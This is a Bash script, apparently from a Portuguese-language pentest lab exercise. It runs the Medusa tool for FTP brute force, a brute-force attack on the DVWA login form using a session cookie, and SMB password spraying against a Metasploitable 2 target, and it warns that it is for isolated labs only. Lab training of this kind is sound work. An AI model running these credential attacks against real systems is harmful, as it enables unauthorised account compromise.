#!/usr/bin/env bash
# ==============================================================================
# 02_medusa_attacks.sh - Execucao controlada dos cenarios com Medusa
# Uso: ./02_medusa_attacks.sh <IP_ALVO> [PHPSESSID_DVWA]
# Exemplo: ./02_medusa_attacks.sh 192.168.56.102 abcdef1234567890
#
# AVISO: Execute APENAS no seu laboratorio isolado (Host-Only) com Metasploitable 2.
# ==============================================================================

set -euo pipefail

if [ "$#" -lt 1 ]; then
    echo "Uso: $0 <IP_DO_METASPLOITABLE2> [PHPSESSID_DVWA]"
    exit 1
fi

TARGET_IP="$1"
PHPSESSID="${2:-}"
WORDLIST_DIR="$(cd "$(dirname "$0")/../wordlists" && pwd)"
OUTPUT_DIR="./evidencias"
mkdir -p "$OUTPUT_DIR"

if ! command -v medusa >/dev/null 2>&1; then
    echo "[!] Medusa nao esta instalado. Instale no Kali com: sudo apt update && sudo apt install medusa"
    exit 1
fi

echo "============================================================"
echo "Laboratorio Medusa - Alvo: $TARGET_IP"
echo "============================================================"

# Cenario 1: Forca Bruta em FTP
echo ""
echo "[1/3] Executando ataque simulado em FTP (porta 21)..."
medusa -h "$TARGET_IP" \
       -U "$WORDLIST_DIR/users.txt" \
       -P "$WORDLIST_DIR/passwords.txt" \
       -M ftp \
       -t 4 \
       -f \
       -O "$OUTPUT_DIR/medusa_ftp.log" || true

# Cenario 2: Automacao em Formulario Web (DVWA - Security: Low)
echo ""
if [ -n "$PHPSESSID" ]; then
    echo "[2/3] Executando ataque simulado em DVWA (/dvwa/vulnerabilities/brute/)..."
    medusa -h "$TARGET_IP" \
           -u admin \
           -P "$WORDLIST_DIR/dvwa_passwords.txt" \
           -M web-form \
           -m FORM:"/dvwa/vulnerabilities/brute/" \
           -m FORM-DATA:"get?username=&password=&Login=Login" \
           -m DENY-SIGNAL:"Username and/or password incorrect." \
           -m CUSTOM-HEADER:"Cookie: PHPSESSID=${PHPSESSID}; security=low" \
           -t 2 \
           -f \
           -O "$OUTPUT_DIR/medusa_dvwa.log" || true
else
    echo "[2/3] Pulando DVWA: informe o cookie PHPSESSID como segundo argumento."
    echo "      Exemplo: $0 $TARGET_IP seu_phpsessid_aqui"
fi

# Cenario 3: Password Spraying em SMB
echo ""
echo "[3/3] Executando Password Spraying em SMB (porta 445)..."
echo "      Testando poucas senhas contra lista de usuarios enumerados..."
while IFS= read -r spray_pass; do
    [ -z "$spray_pass" ] && continue
    echo "      -> Testando senha: $spray_pass"
    medusa -h "$TARGET_IP" \
           -U "$WORDLIST_DIR/users.txt" \
           -p "$spray_pass" \
           -M smbnt \
           -t 2 \
           -O "$OUTPUT_DIR/medusa_smb_spray.log" || true
done < "$WORDLIST_DIR/spraying_passwords.txt"

echo ""
echo "[+] Execucao finalizada. Confira os logs em: $OUTPUT_DIR/"
